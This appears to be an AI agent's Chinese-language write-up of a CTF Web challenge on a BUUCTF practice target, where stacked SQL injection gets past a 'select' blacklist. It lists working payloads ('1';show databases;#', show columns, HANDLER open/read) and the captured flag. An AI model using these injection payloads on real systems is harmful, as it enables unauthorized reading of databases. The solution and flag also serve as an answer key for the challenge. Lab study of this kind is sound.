# [强网杯 2019] 随便注 · 过滤 select 时换一条读取原语

- 日期：2026-11-12（Agent 连做第 3 题）
- 方向：Web / SQLi 堆叠注入（BUUCTF 练习场）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{7f5207ea-7f40-4a9c-a48a-50ae77f1928f}`

## 信号

1. `?inject=1` 回 `Array([0]=>1, [1]=>hahahah)`；`1'` 回 `error 1064 ... near ''1'''`。
2. `1';show databases;#` 成功列出 `supersqli` 等库 → **堆叠查询（multi_query）可用**。
3. `1';select 1;#` 回显 `return preg_match("/select|update|delete|drop|insert|where|\./i",$inject);` —— 连 `.` 都禁。
4. `1' or 1=1#` 能列出 `words` 表全部行，但里面是 `114514|ys` 之类噪声，没有 flag。

## 假设与排序

- **H1**：过滤词表画的是「提交的字符」边界，不是「能做什么」的边界 → 存在**不依赖 select、不含点号**的读取接口。
- H2：必须绕过 select 才能读（去找编码/注释绕过字典）→ 先验低，且成本高。
- H3：改表名 / 改 sql_mode 让原查询吐数据 → 可行但破坏性，放最后。

## 最小验证

| 实验 | 结果 | 排除/确认 |
|---|---|---|
| `show tables;#` | `1919810931114514`、`words` | 目标表是数字表名 |
| `show columns from \`1919810931114514\`;#` | 唯一列 `flag varchar(100)` | 确认数据位置 |
| `handler \`1919810931114514\` open; handler ... read first;#` | `CTF2{...}` | H1 命中 |

`HANDLER` 是 MySQL 的游标式读取接口，语句里既没有 `select` 也没有 `.`，完整落在黑名单之外。

## 突破口

不是「绕 WAF」，而是**换读取原语**：元数据用 `SHOW`、行数据用 `HANDLER`。出题人把 `select` 封死，恰恰是为了逼你想起这些平时不用的等价接口。过滤越严，越该问「有没有另一条语义等价的路」，而不是加 payload 数量。

## 弯路 / 陷阱

- 连 `.` 一起禁 → `information_schema.tables` 这条路当场排除，别浪费请求。
- 数字表名必须用反引号包，否则语法错。
- 改表名/改列那条经典解会破坏靶机数据，非必要不做；`HANDLER` 是只读、最小副作用。

## 沉淀

- 新增 playbook「过滤 select 时换读取原语 · HANDLER」，并把「过滤迷信」升级为可复现模式（SSTI / 本题 / 下两题 → 升信条 #3）。
- 新工具 `scripts/web_sqli_stack.py`（`--probe` 画过滤规则、auto 走 show+HANDLER、`--expr` 覆盖表达式拼接形态）。
